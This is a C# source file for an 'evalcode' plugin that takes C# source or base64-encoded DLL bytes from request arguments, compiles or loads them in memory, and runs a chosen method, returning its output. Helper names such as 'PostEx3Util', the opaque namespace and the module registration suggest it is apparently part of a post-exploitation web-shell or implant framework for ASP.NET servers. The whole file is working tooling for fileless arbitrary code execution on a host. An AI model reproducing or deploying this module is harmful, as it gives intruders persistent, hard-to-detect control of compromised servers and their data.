using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class EvalCodeModule
    {
        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "evalcode";
            o["typeName"] = "EvalCodeModule";
            o["language"] = "csharp";
            o["methods"] = new string[] { "info", "run", "execute", "eval", "compile", "invoke" };
            o["description"] = "Compile C# source in memory (CodeDom) and invoke a type/method, or invoke a .NET assembly type";
            return o;
        }

        public object run(IDictionary<string, object> args) { return Execute(args, false); }
        public object execute(IDictionary<string, object> args) { return Execute(args, false); }
        public object eval(IDictionary<string, object> args) { return Execute(args, false); }
        public object invoke(IDictionary<string, object> args) { return Execute(args, false); }
        public object compile(IDictionary<string, object> args) { return Execute(args, true); }

        private static void AddRef(CompilerParameters cp, Dictionary<string, bool> seen, string path)
        {
            if (string.IsNullOrEmpty(path)) return;
            string key = path.ToLowerInvariant();
            if (seen.ContainsKey(key)) return;
            seen[key] = true;
            try { cp.ReferencedAssemblies.Add(path); } catch (Exception) { }
        }

        private static Assembly CompileSource(string code, List<object> errors, StringBuilder rawErrors)
        {
            CSharpCodeProvider provider = new CSharpCodeProvider();
            ICodeCompiler compiler = provider.CreateCompiler();
            CompilerParameters cp = new CompilerParameters();
            cp.GenerateInMemory = true;
            cp.GenerateExecutable = false;
            cp.IncludeDebugInformation = false;
            cp.CompilerOptions = "/target:library /optimize+ /nologo";
            Dictionary<string, bool> seen = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
            AddRef(cp, seen, typeof(object).Assembly.Location);
            AddRef(cp, seen, typeof(DataSet).Assembly.Location);
            AddRef(cp, seen, typeof(XmlDocument).Assembly.Location);
            AddRef(cp, seen, typeof(System.Drawing.Bitmap).Assembly.Location);
            AddRef(cp, seen, typeof(System.Web.HttpRuntime).Assembly.Location);
            AddRef(cp, seen, typeof(System.Configuration.ConfigurationManager).Assembly.Location);
            Assembly[] loaded = AppDomain.CurrentDomain.GetAssemblies();
            for (int i = 0; i < loaded.Length; i++)
            {
                try
                {
                    string loc = loaded[i].Location;
                    if (!string.IsNullOrEmpty(loc) && File.Exists(loc)) AddRef(cp, seen, loc);
                }
                catch (Exception) { }
            }
            CompilerResults cr = compiler.CompileAssemblyFromSource(cp, code);
            bool hasError = false;
            for (int i = 0; i < cr.Errors.Count; i++)
            {
                CompilerError ce = cr.Errors[i];
                if (!ce.IsWarning) hasError = true;
                Dictionary<string, object> item = new Dictionary<string, object>();
                item["isWarning"] = ce.IsWarning;
                item["errorNumber"] = ce.ErrorNumber ?? "";
                item["line"] = ce.Line;
                item["column"] = ce.Column;
                item["errorText"] = ce.ErrorText ?? "";
                errors.Add(item);
                if (rawErrors.Length > 0) rawErrors.Append("\n");
                rawErrors.Append("[" + (ce.IsWarning ? "Warning" : "Error") + "][" + ce.ErrorNumber + "] Line:" + ce.Line
                    + " Column:" + ce.Column + " ErrorText:" + ce.ErrorText);
            }
            if (hasError || cr.CompiledAssembly == null) return null;
            return cr.CompiledAssembly;
        }

        private static Type[] SafeTypes(Assembly asm)
        {
            try { return asm.GetTypes(); }
            catch (ReflectionTypeLoadException rtle)
            {
                Type[] ts = rtle.Types;
                List<Type> ok = new List<Type>();
                if (ts != null)
                {
                    for (int i = 0; i < ts.Length; i++) if (ts[i] != null) ok.Add(ts[i]);
                }
                return ok.ToArray();
            }
        }

        private static Type FindType(Assembly asm, string typeName, out string[] available)
        {
            Type[] types = SafeTypes(asm);
            List<string> names = new List<string>();
            for (int i = 0; i < types.Length; i++)
            {
                Type t = types[i];
                if (t.FullName == null || t.FullName.StartsWith("<")) continue;
                if (names.Count < 40) names.Add(t.FullName);
            }
            available = names.ToArray();
            if (typeName.Length > 0)
            {
                Type t = asm.GetType(typeName, false, true);
                if (t != null) return t;
                string low = typeName.ToLowerInvariant();
                for (int i = 0; i < types.Length; i++)
                {
                    Type c = types[i];
                    if (c.FullName == null) continue;
                    if (c.FullName.ToLowerInvariant() == low) return c;
                    if (c.Name.ToLowerInvariant() == low) return c;
                    if (c.FullName.ToLowerInvariant().EndsWith("." + low)) return c;
                }
                return null;
            }
            Dictionary<string, bool> preferred = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
            preferred["Run"] = true;
            preferred["run"] = true;
            preferred["Execute"] = true;
            preferred["Main"] = true;
            for (int i = 0; i < types.Length; i++)
            {
                Type c = types[i];
                if (c.FullName == null || c.FullName.StartsWith("<")) continue;
                if (!c.IsClass) continue;
                if (c.IsAbstract) continue;
                MethodInfo[] ms = c.GetMethods(BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Static | BindingFlags.Instance | BindingFlags.DeclaredOnly);
                for (int j = 0; j < ms.Length; j++)
                {
                    if (preferred.ContainsKey(ms[j].Name)) return c;
                }
            }
            for (int i = 0; i < types.Length; i++)
            {
                Type c = types[i];
                if (c.FullName == null || c.FullName.StartsWith("<")) continue;
                if (c.IsClass && !c.IsAbstract) return c;
            }
            return null;
        }

        private static MethodInfo FindMethod(Type type, string methodName)
        {
            MethodInfo[] ms = type.GetMethods(BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Static | BindingFlags.Instance);
            if (methodName.Length > 0)
            {
                MethodInfo ci = null;
                for (int i = 0; i < ms.Length; i++)
                {
                    if (string.Equals(ms[i].Name, methodName, StringComparison.Ordinal)) return ms[i];
                    if (string.Equals(ms[i].Name, methodName, StringComparison.OrdinalIgnoreCase) && ci == null) ci = ms[i];
                }
                return ci;
            }
            string[] order = new string[] { "Run", "run", "Execute", "execute", "Main", "Invoke", "invoke" };
            for (int k = 0; k < order.Length; k++)
            {
                for (int i = 0; i < ms.Length; i++)
                {
                    if (string.Equals(ms[i].Name, order[k], StringComparison.OrdinalIgnoreCase)) return ms[i];
                }
            }
            MethodInfo ts = type.GetMethod("ToString", new Type[0]);
            if (ts != null && ts.DeclaringType != typeof(object)) return ts;
            return null;
        }

        private static object ConvertArg(object v, Type target)
        {
            if (target == typeof(object)) return v;
            if (v == null) return target.IsValueType ? Activator.CreateInstance(target) : null;
            if (target == typeof(string))
            {
                byte[] sb = v as byte[];
                if (sb != null) return Encoding.UTF8.GetString(sb);
                return v.ToString();
            }
            if (target == typeof(byte[]))
            {
                if (v is byte[]) return v;
                string s = v.ToString();
                try { return Wb64.Decode(s); } catch (Exception) { return Encoding.UTF8.GetBytes(s); }
            }
            if (target == typeof(bool))
            {
                if (v is bool) return v;
                string s = v.ToString().Trim().ToLowerInvariant();
                return s == "true" || s == "1" || s == "yes";
            }
            if (target.IsEnum) return Enum.Parse(target, v.ToString(), true);
            if (v.GetType() == target) return v;
            try { return Convert.ChangeType(v, target); }
            catch (Exception)
            {
                if (target.IsPrimitive || target == typeof(decimal) || target == typeof(DateTime))
                {
                    try { return Convert.ChangeType(v.ToString(), target); } catch (Exception) { }
                }
                return null;
            }
        }

        private static object[] BuildInvokeArgs(MethodInfo method, IDictionary<string, object> args)
        {
            ParameterInfo[] ps = method.GetParameters();
            if (ps.Length == 0) return new object[0];
            object argv = null;
            string[] keys = new string[] { "args", "arguments", "invokeArgs", "parameters" };
            for (int i = 0; i < keys.Length; i++)
            {
                object tmp;
                if (args.TryGetValue(keys[i], out tmp) && tmp != null) { argv = tmp; break; }
            }
            if (argv is string)
            {
                string s = ((string)argv).Trim();
                if (s.StartsWith("[") || s.StartsWith("{"))
                {
                    try { argv = Json.Parse(s); } catch (Exception) { }
                }
            }
            object[] outArgs = new object[ps.Length];
            IList list = argv as IList;
            IDictionary dict = argv as IDictionary;
            for (int i = 0; i < ps.Length; i++)
            {
                object raw = null;
                if (dict != null)
                {
                    if (dict.Contains(ps[i].Name)) raw = dict[ps[i].Name];
                }
                else if (list != null)
                {
                    if (ps.Length == 1 && list.Count == 1) raw = list[0];
                    else if (i < list.Count) raw = list[i];
                }
                else if (i == 0 && argv != null)
                {
                    raw = argv;
                }
                outArgs[i] = ConvertArg(raw, ps[i].ParameterType);
            }
            return outArgs;
        }

        private static string ValueText(object v)
        {
            if (v == null) return "";
            if (v is string) return (string)v;
            if (v is byte[])
            {
                byte[] b = (byte[])v;
                try
                {
                    UTF8Encoding strict = new UTF8Encoding(false, true);
                    return strict.GetString(b);
                }
                catch (Exception)
                {
                    return Convert.ToBase64String(b);
                }
            }
            return v.ToString();
        }

        private static object Execute(IDictionary<string, object> args, bool compileOnly)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            StringWriter so = new StringWriter();
            StringWriter se = new StringWriter();
            TextWriter oldOut = Console.Out;
            TextWriter oldErr = Console.Error;
            try
            {
                string code = Util.StrArg(args, new string[] { "code", "source", "codeText", "snippet" }, "");
                if (code.Length == 0)
                {
                    byte[] cb = PostEx3Util.DecodeB64(args, new string[] { "codeBase64", "codeBytes", "sourceBase64" });
                    if (cb != null && cb.Length > 0) code = Encoding.UTF8.GetString(cb);
                }
                byte[] dll = PostEx3Util.DecodeB64(args, new string[] { "dllBase64", "dllBytes", "assemblyBase64", "assemblyBytes" });
                if (dll == null || dll.Length == 0)
                {
                    string df = Util.StrArg(args, new string[] { "dllFile", "assemblyFile", "dllPath", "assemblyPath" }, "");
                    if (df.Length > 0 && File.Exists(df)) dll = File.ReadAllBytes(df);
                }
                bool hasDll = dll != null && dll.Length > 0;
                string typeName = Util.StrArg(args, new string[] { "className", "typeName", "fullTypeName", "class", "entryType" }, "").Trim();
                string methodName = Util.StrArg(args, new string[] { "method", "methodName", "entry", "function" }, "").Trim();
                if (compileOnly) compileOnly = Util.BoolArg(args, new string[] { "compileOnly" }, true);
                if (!hasDll && code.Trim().Length == 0)
                {
                    return PostEx3Util.Error("EVALCODE_EMPTY", "either code/source or dllBase64/dllFile is required");
                }
                Assembly asm = null;
                string mode = hasDll ? "assembly" : "source";
                if (compileOnly && !hasDll)
                {
                    List<object> errs = new List<object>();
                    StringBuilder raw = new StringBuilder();
                    Assembly probe = CompileSource(code, errs, raw);
                    Dictionary<string, object> r = new Dictionary<string, object>();
                    r["success"] = probe != null;
                    r["mode"] = "compile";
                    r["language"] = "csharp";
                    r["compileErrors"] = errs;
                    r["output"] = probe != null ? "compile ok" : raw.ToString();
                    if (probe == null)
                    {
                        r["error"] = new Dictionary<string, object>();
                        ((Dictionary<string, object>)r["error"])["code"] = "COMPILE_ERROR";
                        ((Dictionary<string, object>)r["error"])["message"] = errs.Count > 0 ? "C# compile failed" : "C# compile failed";
                        r["message"] = "C# compile failed";
                    }
                    return r;
                }
                if (hasDll)
                {
                    asm = Assembly.Load(dll);
                }
                else
                {
                    List<object> errs = new List<object>();
                    StringBuilder raw = new StringBuilder();
                    asm = CompileSource(code, errs, raw);
                    if (asm == null)
                    {
                        Dictionary<string, object> r = PostEx3Util.Error("COMPILE_ERROR", raw.Length > 0 ? raw.ToString() : "C# compile failed");
                        r["compileErrors"] = errs;
                        r["mode"] = "source";
                        r["language"] = "csharp";
                        r["output"] = raw.ToString();
                        return r;
                    }
                }
                string[] available;
                Type type = FindType(asm, typeName, out available);
                if (type == null)
                {
                    Dictionary<string, object> r = PostEx3Util.Error("TYPE_NOT_FOUND", "type not found: " + typeName);
                    if (available != null && available.Length > 0) r["availableTypes"] = available;
                    r["mode"] = mode;
                    return r;
                }
                MethodInfo method = FindMethod(type, methodName);
                if (method == null)
                {
                    Dictionary<string, object> r = PostEx3Util.Error("METHOD_NOT_FOUND", "method not found: " + (methodName.Length > 0 ? methodName : "(Run/ToString)") + " on " + type.FullName);
                    return r;
                }
                object instance = null;
                if (!method.IsStatic)
                {
                    if (type.IsAbstract || type.IsInterface)
                    {
                        return PostEx3Util.Error("INVOKE_ERROR", "type " + type.FullName + " is abstract/interface and method " + method.Name + " is not static");
                    }
                    instance = Activator.CreateInstance(type, true);
                }
                object[] invokeArgs = BuildInvokeArgs(method, args);
                Console.SetOut(so);
                Console.SetError(se);
                object rv = null;
                Exception thrown = null;
                try
                {
                    rv = method.Invoke(instance, invokeArgs);
                }
                catch (TargetInvocationException tie)
                {
                    thrown = tie.InnerException != null ? tie.InnerException : tie;
                }
                catch (Exception ex)
                {
                    thrown = ex;
                }
                finally
                {
                    Console.SetOut(oldOut);
                    Console.SetError(oldErr);
                }
                if (thrown != null)
                {
                    Dictionary<string, object> r = PostEx3Util.Error("EVAL_RUNTIME_ERROR", PostEx3Util.RootMessage(thrown));
                    r["mode"] = mode;
                    r["language"] = "csharp";
                    r["className"] = type.FullName;
                    r["method"] = method.Name;
                    r["output"] = so.ToString() + se.ToString();
                    r["stdout"] = so.ToString();
                    r["stderr"] = se.ToString();
                    r["details"] = thrown.ToString();
                    return r;
                }
                string result = ValueText(rv);
                string stdout = so.ToString();
                string stderr = se.ToString();
                o["success"] = true;
                o["mode"] = mode;
                o["language"] = "csharp";
                o["className"] = type.FullName;
                o["method"] = method.Name;
                o["exitCode"] = 0;
                o["result"] = result;
                o["stdout"] = stdout;
                o["stderr"] = stderr;
                string output = result;
                if (stdout.Length > 0)
                {
                    output = result.Length > 0 ? (stdout + (stdout.EndsWith("\n") ? "" : "\n") + result) : stdout;
                }
                o["output"] = output;
                if (stderr.Length > 0) o["message"] = stderr;
                return o;
            }
            catch (Exception ex)
            {
                Console.SetOut(oldOut);
                Console.SetError(oldErr);
                Dictionary<string, object> r = PostEx3Util.Error("EVALCODE_ERROR", PostEx3Util.RootMessage(ex));
                r["details"] = ex.ToString();
                return r;
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("evalcode", new EvalCodeModule());
        }
    }
}
